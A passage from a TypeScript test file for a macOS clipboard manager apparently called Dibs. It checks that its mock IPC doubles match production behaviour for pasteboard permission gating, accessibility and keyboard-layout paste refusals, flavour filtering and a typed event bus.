   * field. So `DIBS-407` criterion 1 (the gate present, three rows, the Paste row
   * reading `Ask macOS`) could not be reached in `dev:web` at all, and criterion 3 (the
   * gate absent, two rows) was reachable only by a hard-coded value that happened to be
   * the wrong one for this machine. Both are reachable now and the pair is always one a
   * real Mac could report. The comment that used to justify `false` here cited *"not a
   * grant state"*, which is the reason it can never read "granted" — not a reason the
   * gate is absent.
   */
  it('derives the pasteboard gate from the macOS version, and both answers are reachable', async () => {
    const onThisMachine = await mockInvoke<{ pasteboardGated: boolean; osVersion: string }>(
      'permissions_state',
      {},
    );
    // The default is this machine: 26.6, gated. An assertion about the default, which is
    // what it can now be — before the setter existed it was an assertion about the only
    // reachable value and read identically.
    expect(onThisMachine).toMatchObject({ pasteboardGated: true, osVersion: '26.6' });

    __setOsVersion('15.3');
    expect(
      await mockInvoke<{ pasteboardGated: boolean; osVersion: string }>('permissions_state', {}),
    ).toMatchObject({ pasteboardGated: false, osVersion: '15.3' });

    // The boundary itself, which is the number that would move if somebody guessed.
    __setOsVersion('15.4');
    expect(
      await mockInvoke<{ pasteboardGated: boolean }>('permissions_state', {}),
    ).toMatchObject({ pasteboardGated: true });

    __resetMock();
    expect(
      await mockInvoke<{ pasteboardGated: boolean; osVersion: string }>('permissions_state', {}),
    ).toMatchObject({ pasteboardGated: true, osVersion: '26.6' });
  });

  /**
   * The two reasons paste-back fails are independent, and the harness must be able to
   * produce either — or both.
   *
   * A layout with no `v` is not a permission: `com.apple.keylayout.Turkmen` ships with
   * macOS and the Turkmen alphabet has none, so no grant makes ⌘V sendable there. A mock
   * that collapsed the pair would make the banner's precedence rule unreachable in
   * `npm run dev:web`, which is the only place a session without a signing identity can
   * look at it at all.
   */
  it('reports the layout refusal and the missing grant as separate facts', async () => {
    __setLayoutWithoutV('Turkmen');
    const onlyLayout = await mockInvoke<{ accessibility: boolean; layoutWithoutV: string | null }>(
      'paste_readiness',
      {},
    );
    expect(onlyLayout).toEqual({ accessibility: true, layoutWithoutV: 'Turkmen' });

    __setAccessibilityGranted(false);
    const both = await mockInvoke<{ accessibility: boolean; layoutWithoutV: string | null }>(
      'paste_readiness',
      {},
    );
    expect(both).toEqual({ accessibility: false, layoutWithoutV: 'Turkmen' });
  });

  it('matches production when the paste target changes after the clipboard write', async () => {
    const [clip] = await mockInvoke<Clip[]>('list_clips', {
      query: '',
      mode: 'exact',
      sort: 'firstCopiedAt',
      limit: 1,
    });
    __setPasteTargetChanged(true);

    await expect(mockInvoke('paste_clip', { id: clip!.id, plain: false })).rejects.toThrow(
      'Copied, not pasted — the application in front changed. Return to the application you meant to paste into, then press ⌘V.',
    );
    expect(mockPastes()).toHaveLength(1);
  });

  it('answers ask_selection with null, because there is no frontmost app to ask', async () => {
    // The ungated text-only read is gone from Rust, and from here (`tests/ipc_contract.rs` holds
    // both sides to it); `ask_selection` is the one read, and a browser tab has nothing selected
    // for it unless a scenario sets something (`__setAskSelection`).
    await mockInvoke('set_setting', { key: 'ai.enabled', value: true });
    await expect(mockInvoke('ask_selection', { fresh: true })).resolves.toBeNull();
  });
});

/**
 * The two doubles on the paste path, asked the same question.
 *
 * Reaching across to `src/surfaces/clipboard/testing.ts` from here is deliberate and
 * narrow: `40-validation/fixture-contract.md` §9's first open question is that
 * *"nothing asserts that a mock arm answers what Rust answers"*, and the cheaper half
 * of it — nothing asserted that the two doubles answer each other — is what let
 * `testing.ts` ship with no `permissions_state` arm at all while `src/ipc/mock.ts` had
 * one, so the Permissions pane's tests had to build a **fourth** double of their own
 * (`src/surfaces/settings/PermissionsPane.test.tsx:17-43`).
 */
describe('the paste-path doubles answer each other', () => {
  it('both derive the pasteboard gate from the OS version, and both reach either answer', async () => {
    const { fake, invoke: fakeInvoke, resetFake } = await import('../surfaces/clipboard/testing');
    resetFake();

    type Report = { accessibility: boolean; pasteboardGated: boolean; osVersion: string };
    const fromMock = () => mockInvoke<Report>('permissions_state', {});
    const fromFake = () => fakeInvoke<Report>('permissions_state', {});

    expect(await fromFake()).toEqual(await fromMock());

    __setOsVersion('15.3');
    fake.osVersion = '15.3';
    const older = await fromFake();
    expect(older).toEqual(await fromMock());
    expect(older.pasteboardGated).toBe(false);

    resetFake();
    __resetMock();
    const back = await fromFake();
    expect(back).toEqual(await fromMock());
    expect(back.pasteboardGated).toBe(true);
  });

  it('both keep plain: true, plain: false and absent apart, and both filter the flavours', async () => {
    const { fake, invoke: fakeInvoke, makeClip, resetFake } = await import(
      '../surfaces/clipboard/testing'
    );
    resetFake();
    const styled = makeClip({
      id: 'styled',
      flavors: [
        { uti: 'public.html', byteSize: 64 as unknown as bigint, inline: true },
        { uti: 'public.utf8-plain-text', byteSize: 12 as unknown as bigint, inline: true },
      ],
    });
    fake.clips = [styled];

    const id = (await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1 }))[0]!
      .id;
    __setClipFlavors(id, styled.flavors);

    for (const plain of [true, false, undefined]) {
      const args = plain === undefined ? { id } : { id, plain };
      await mockInvoke('paste_clip', args);
      await fakeInvoke('paste_clip', plain === undefined ? { id: 'styled' } : { id: 'styled', plain });
    }

    expect(fake.pastes.map((paste) => paste.plain)).toEqual([true, false, undefined]);
    expect(mockPastes().map((paste) => paste.plain)).toEqual([true, false, undefined]);
    expect(fake.pastes.map((paste) => paste.flavors.map((flavor) => flavor.uti))).toEqual(
      mockPastes().map((paste) => paste.flavors.map((flavor) => flavor.uti)),
    );
    // And the filter actually fired, so the agreement above is not two doubles agreeing
    // to do nothing.
    expect(fake.pastes[0]!.flavors.map((flavor) => flavor.uti)).toEqual([
      'public.utf8-plain-text',
    ]);
    expect(fake.pastes[1]!.flavors).toHaveLength(2);

    resetFake();
  });

  /**
   * Both refuse the keystroke where Rust does — which is the corollary in `AGENTS.md` §1.5,
   * *"a fake must not accept what production refuses"*, and the second artefact of roadmap
   * step 14.
   *
   * `ipc::commands::paste_clip` writes the board, marks it, and only then calls
   * `state.paster.paste()` with `?` — so with `behavior.pasteAutomatically` on (its default,
   * `unwrap_or(true)`) and the grant missing, the real command **rejects, after the copy, and
   * before it hides the panel**. Both doubles used to resolve. That made every test that
   * pressed ↵ with `accessibilityGranted = false` exercise the surface's `.then` branch,
   * which production only reaches with the setting off, and left the `.catch` branch —
   * the one every real user with no grant gets — covered only by tests that remembered to
   * seed `fake.failures` by hand. A user read "Paste failed" on that path while the suite
   * was green.
   *
   * Order is Rust's: the grant first, the layout second (`MacPaster::post_command_v`,
   * mirrored by `FakePaster::paste`). Messages are `PlatformError`'s `Display`
   * (`platform/mod.rs`) verbatim, because `refusedPasteBack` matches on them.
   */
  it('both refuse the keystroke where Rust does: after the copy, grant first, and only when pasting', async () => {
    const { fake, invoke: fakeInvoke, makeClip, resetFake } = await import(
      '../surfaces/clipboard/testing'
    );
    const DENIED = 'accessibility permission not granted';
    const NO_V =
      'no key on the Turkmen keyboard layout types "v", so Dibs cannot press ⌘V for you — ' +
      "the clip is on the clipboard; paste it from the app's Edit menu";

    async function both(
      set: { granted: boolean; layout: string | null; pasteAutomatically?: boolean },
    ): Promise<{ mock: unknown; fake: unknown; mockPaste: unknown; fakePaste: unknown }> {
      resetFake();
      __resetMock();
      fake.clips = [makeClip({ id: 'c1' })];
      const id = (await mockInvoke<Clip[]>('list_clips', { query: '', mode: 'exact', sort: 'firstCopiedAt', limit: 1 }))[0]!
        .id;
      fake.accessibilityGranted = set.granted;
      fake.layoutWithoutV = set.layout;
      __setAccessibilityGranted(set.granted);
      __setLayoutWithoutV(set.layout);
      if (set.pasteAutomatically !== undefined) {
        fake.settings['behavior.pasteAutomatically'] = set.pasteAutomatically;
        await mockInvoke('set_setting', {
          key: 'behavior.pasteAutomatically',
          value: set.pasteAutomatically,
        });
      }
      const outcome = (p: Promise<unknown>) =>
        p.then(
          () => 'resolved',
          (err: unknown) => (err instanceof Error ? err.message : String(err)),
        );
      const mock = await outcome(mockInvoke('paste_clip', { id }));
      const fakeOutcome = await outcome(fakeInvoke('paste_clip', { id: 'c1' }));
      const shape = (paste: { surfaceHidden: boolean } | undefined) =>
        paste === undefined ? 'no board write' : { surfaceHidden: paste.surfaceHidden };
      return {
        // The mock prefixes its own refusals with `mock IPC:`; a Rust `Display` has no prefix,
        // and neither may a double's copy of one.
        mock,
        fake: fakeOutcome,
        mockPaste: shape(mockPastes()[0]),
        fakePaste: shape(fake.pastes[0]),
      };
    }

    // The grant missing: refused, but the clip is on the board and the panel stays up.
    expect(await both({ granted: false, layout: null })).toEqual({
      mock: DENIED,
      fake: DENIED,
      mockPaste: { surfaceHidden: false },
      fakePaste: { surfaceHidden: false },
    });
    // A layout with no `v`: the same shape, with the sentence that names the layout.
    expect(await both({ granted: true, layout: 'Turkmen' })).toEqual({
      mock: NO_V,
      fake: NO_V,
      mockPaste: { surfaceHidden: false },
      fakePaste: { surfaceHidden: false },
    });
    // Both at once: the grant is checked first, so the grant is what is reported.
    expect(await both({ granted: false, layout: 'Turkmen' })).toMatchObject({ mock: DENIED, fake: DENIED });
    // With paste-back switched off nothing tries to press ⌘V, so nothing is refused — the
    // case the surface's `.then` branch was written for.
    expect(await both({ granted: false, layout: 'Turkmen', pasteAutomatically: false })).toEqual({
      mock: 'resolved',
      fake: 'resolved',
      mockPaste: { surfaceHidden: true },
      fakePaste: { surfaceHidden: true },
    });
    // The control: an ordinary machine pastes and hides.
    expect(await both({ granted: true, layout: null })).toEqual({
      mock: 'resolved',
      fake: 'resolved',
      mockPaste: { surfaceHidden: true },
      fakePaste: { surfaceHidden: true },
    });

    resetFake();
  });
});

describe('typed event bus (src/ipc/events.ts)', () => {
  it('delivers a typed event fired via emitMock to onDibsEvent subscribers', async () => {
    const received: string[] = [];
    const unsubscribe = await onDibsEvent('clip:removed', (payload) => {
      received.push(payload.id);
    });

    emitMock('clip:removed', { id: 'clip-123' });
    expect(received).toEqual(['clip-123']);

    unsubscribe();
    emitMock('clip:removed', { id: 'clip-456' });
    expect(received).toEqual(['clip-123']);
  });
});
